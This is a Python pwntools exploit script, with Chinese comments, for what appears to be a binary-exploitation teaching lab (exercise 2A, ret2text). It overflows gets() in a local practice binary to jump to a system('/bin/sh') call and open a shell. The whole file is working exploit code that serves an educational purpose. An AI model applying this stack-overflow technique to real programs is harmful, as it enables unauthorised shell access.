#!/usr/bin/env python3
# 实验 2A - ret2text
#
# main() 里的 gets(s) 溢出, 覆盖 main() 的返回地址, 直接跳回代码段里
# secure() 中 system("/bin/sh") 的调用点 (正常流程要先猜中 secretcode 才能到那里)。
#
# 用法: python3 exp.py            拿到交互式 shell
#       python3 exp.py id         非交互: 在拿到的 shell 里执行命令后退出 (./run.sh all 用它做自动验证)
import sys
from pwn import *

context(os='linux', arch='i386')

elf = ELF('./ret2text')

# 从 s 首地址到 main() 返回地址的距离 = ebp - s + 4 (跳过保存的 ebp), 由 tools/find_offset.py 量得
offset = 0x6c + 4

# system("/bin/sh") 调用点: secure() 里把 "/bin/sh" 的地址放到栈上作为 system 参数的那条指令 (call system 的前一条)。
# 跳到这里, esp 指向的内容会被覆盖成 "/bin/sh" 的地址, 随后的 call system 就以它为参数。
# 机器码: "mov dword ptr [esp], imm32" = c7 04 24 <imm32>, 另一种写法 "push imm32" = 68 <imm32>
bin_sh_addr = next(elf.search(b'/bin/sh\x00'))
for code in (b'\xc7\x04\x24', b'\x68'):
    system_call_addr = next(elf.search(code + p32(bin_sh_addr)), None)
    if system_call_addr is not None:
        break
else:
    sys.exit('[!] 没有找到 system("/bin/sh") 的调用点')
log.info('system("/bin/sh") 调用点: %#x', system_call_addr)

payload = b'A' * offset + p32(system_call_addr)

sh = process('./ret2text')
sh.sendline(payload)

if len(sys.argv) > 1:                       # 非交互: 拿到 shell 后执行给定命令, 供 ./run.sh all 自动验证
    try:
        sh.recvrepeat(0.3)                   # 先等目标程序把第一行读走, 否则命令会被它提前读进自己的 stdio 缓冲区
        sh.sendline(' '.join(sys.argv[1:]).encode())
        print(sh.recvrepeat(1).decode(errors='replace'), end='')
    except (EOFError, OSError):             # 进程已经崩溃, 说明没有拿到 shell
        sys.exit('[!] exploit failed: process died')
    sh.close()
else:
    sh.interactive()
